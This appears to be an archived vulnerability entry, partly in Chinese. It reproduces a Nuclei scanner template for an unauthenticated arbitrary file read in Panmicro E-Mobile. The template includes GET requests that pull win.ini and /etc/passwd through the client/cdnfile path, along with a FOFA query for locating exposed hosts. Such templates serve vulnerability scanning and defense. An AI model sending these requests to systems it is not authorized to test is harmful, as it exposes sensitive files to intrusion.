---
title: 'panmicro-arbitrary-file-read: Panmicro E-Mobile System - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: panmicro
product: Panmicro E-Mobile System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/panmicro-arbitrary-file-read.yaml
biupoc_url: https://poc.biu.life/ti/GlcooklGjM7BGxi-y43u-Mw2OrY9sycXqyynE_djPggl_EG9seR53u-Xo81hnqFAYjTmMhwGc4ize6YCxwoZR2p5jn4K_wpGrX4B93hRcNnx9f5h
references:
- https://s4e.io/tools/panmicro-e-mobile-system-arbitrary-file-read
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
---

# panmicro-arbitrary-file-read: Panmicro E-Mobile System - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GlcooklGjM7BGxi-y43u-Mw2OrY9sycXqyynE_djPggl_EG9seR53u-Xo81hnqFAYjTmMhwGc4ize6YCxwoZR2p5jn4K_wpGrX4B93hRcNnx9f5h) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Panmicro E-Mobile System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Panmicro E-Mobile client/cdnfile interface has an arbitrary file reading vulnerability. Unauthenticated attackers can use this vulnerability to read important system files, database configuration files, and so on.

## PoC

```yaml
id: panmicro-arbitrary-file-read

info:
  name: Panmicro E-Mobile System - Arbitrary File Read
  author: s4e-io
  severity: high
  description: |
    The Panmicro E-Mobile client/cdnfile interface has an arbitrary file reading vulnerability. Unauthenticated attackers can use this vulnerability to read important system files, database configuration files, and so on.
  reference:
    - http://cn-sec.com/archives/3182931.html
    - https://cn-sec.com/archives/3188605.html
  metadata:
    verified: true
    max-request: 2
    vendor: panmicro
    product: e-mobile-system
    fofa-query: app="泛微-EMobile"
  tags: panmicro,e-mobile,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/client/cdnfile/1C/Windows/win.ini?windows"
      - "{{BaseURL}}/client/cdnfile/C/etc/passwd?linux"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body,"bit app support","fonts","extensions") || regex("root:.*:0:0:", body)'
          - 'contains_any(header,"application/octet-stream", "text/plain")'
          - 'contains(header," attachment; filename=")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a0047304502205f341075adc19dc549dcae50179197ddda37232e1fbbad2116fd0b9476a7f25f022100cc87b03630e3320b8141c32c02453efd0a23ebdf28c1c1ef6c32bf218dc52c20:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_panmicro-arbitrary-file-read-panmicro-e-mobile-system-arbitrary-file-read.yaml`](../../pocs/2025/2025_panmicro-arbitrary-file-read-panmicro-e-mobile-system-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/panmicro-arbitrary-file-read.yaml
- https://s4e.io/tools/panmicro-e-mobile-system-arbitrary-file-read
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
